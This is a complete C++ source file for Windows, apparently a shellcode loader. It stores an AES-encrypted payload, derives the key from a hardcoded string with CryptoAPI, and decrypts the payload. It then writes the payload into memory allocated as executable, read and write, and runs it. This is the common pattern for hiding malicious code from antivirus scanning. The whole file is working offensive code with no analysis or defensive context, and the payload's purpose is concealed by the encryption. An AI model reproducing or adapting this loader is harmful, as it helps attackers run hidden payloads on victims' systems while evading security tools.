#include <windows.h>
#include <wincrypt.h>
#include <iostream>
#include <vector>
#include <iomanip>
#include <string>

#pragma comment(lib, "advapi32.lib")

unsigned char encrypted_shellcode[] = "\xda\xa5\x44\xf9\xc2\xd5\x60\xbb\xfd\xe6\xff\xd6\x58\x4a\x78\xf3"
"\x46\x04\xbe\x42\x4c\x78\xfb\x6b\x96\x2a\x14\xba\x1c\xdd\xd8\xd5"
"\x4c\xf3\x2b\xa6\x83\x7c\xfb\xf5\x33\x37\x6f\x03\x54\xeb\xf1\x45"
"\xe6\x73\xfe\x5d\x6c\x6c\x86\x1e\x72\x85\x2e\xe5\x8f\x70\x9f\x70"
"\xe7\xe6\xa1\x0a\x9c\xf8\xb2\x34\x35\x43\x55\xb3\x0c\x26\x32\xa6"
"\xa8\x78\x8e\xb9\x1b\x22\xde\xd2\x91\x5b\xa9\xa8\x98\x43\xb3\x1a"
"\x52\x54\x68\x3f\xbc\x0f\x62\x55\x01\xcf\x20\xf1\x75\x5c\x16\x4e"
"\xc4\xc8\x17\x41\x71\xb3\x22\x00\x22\x9d\xc7\x35\xbb\xb8\x4c\x34"
"\xdf\x87\x6c\x32\x90\x28\xaa\x7d\xf2\x12\x0d\x4a\x2b\x62\x6e\x1c"
"\x86\x51\x59\x1f\xb6\x41\x2d\xeb\x33\x2e\xf6\x8b\xd3\x46\xdf\x3e"
"\x08\xfc\x97\x80\x42\xe0\xa5\xa6\x5a\x58\xac\x1e\x32\xa6\xee\x94"
"\x51\xd7\x00\x93\xa0\xa0\x4a\xb0\xd5\xbe\x49\x04\xe2\xee\xba\x94"
"\x5a\xae\x62\xeb\x8c\x61\x7c\x32\xd5\x1d\x40\xbb\xc9\xe6\xd2\xcd"
"\x44\x51\x3b\xf0\x76\xa3\x79\x8d\xc8\xfe\xda\x11\x41\xe6\x57\x2b"
"\xe6\xd5\x7b\x01\xc3\x6a\x30\xb7\xc4\x13\xf3\xf4\x34\x42\xc2\x05"
"\xaa\xfe\x33\xc4\xf1\x98\xac\x9e\x2f\x9b\x8f\x14\x9b\x44\x9c\xd0"
"\xed\xb0\x4c\xa4\x9a\x2a\x65\xca\x7e\xff\xe1\x31\x18\x0e\xbb\x94"
"\x0d\x13\x7d\x2c\xc9\xc7\xff\xaa\x35\x8c\x67\xd6\xca\x8b\xc8\xc6";

DWORD encrypted_len = sizeof(encrypted_shellcode) - 1;


int main()
{
    std::vector<BYTE> buffer(encrypted_shellcode, encrypted_shellcode + encrypted_len);

    BYTE key[16] = { 'S','E','C','R','E','T','K','E','Y','1','2','3','4','5','6','7' };
    BYTE iv[16] = { 0 };

    HCRYPTPROV hProv = 0;
    HCRYPTKEY  hKey = 0;
    HCRYPTHASH hHash = 0;

    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
    {
        std::cerr << "CryptAcquireContext failed: " << GetLastError() << "\n";
        return 1;
    }

    if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash))
    {
        std::cerr << "CryptCreateHash failed: " << GetLastError() << "\n";
		return 1;
    }

    if (!CryptHashData(hHash, key, sizeof(key), 0))
    {
        std::cerr << "CryptHashData failed: " << GetLastError() << "\n";
		return 1;
    }

    if (!CryptDeriveKey(hProv, CALG_AES_128, hHash, 0x00800000, &hKey)) // 0x00800000 = PLAINTEXTKEYBLOB
    {
        std::cerr << "CryptDeriveKey failed: " << GetLastError() << "\n";
		return 1;
    }

    if (!CryptSetKeyParam(hKey, KP_IV, iv, 0))
    {
        std::cerr << "CryptSetKeyParam(KP_IV) failed: " << GetLastError() << "\n";
		return 1;
    }

    // ────────────────────────────────────────────────
    //                DECRYPTION
    // ────────────────────────────────────────────────
    DWORD dataLen = (DWORD)buffer.size();
    DWORD bufLen = dataLen;

    if (!CryptDecrypt(hKey, 0, TRUE, 0, buffer.data(), &dataLen))
    {
        std::cerr << "CryptDecrypt failed: " << GetLastError() << "\n";
		return 1;
    }

    // dataLen now contains the real decrypted length (without padding)
    std::cout << "[+] Decrypted length: " << dataLen << " bytes\n";

    // Optional: show first ~64 bytes in hex
    std::cout << "First bytes: ";
    for (DWORD i = 0; i < min(64UL, dataLen); ++i)
    {
        printf("%02x ", buffer[i]);
        if ((i & 15) == 15) printf("\n             ");
    }
    printf("\n\n");

    LPVOID exec_mem = VirtualAlloc(NULL, dataLen, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!exec_mem)
    {
        std::cerr << "VirtualAlloc failed: " << GetLastError() << "\n";
        return 1;
    }

    memcpy(exec_mem, buffer.data(), dataLen);

    std::cout << "[!] Executing shellcode ...\n";

    ((void(*)())exec_mem)();

    // If the shellcode returns (very rare), we reach here
    VirtualFree(exec_mem, 0, MEM_RELEASE);

}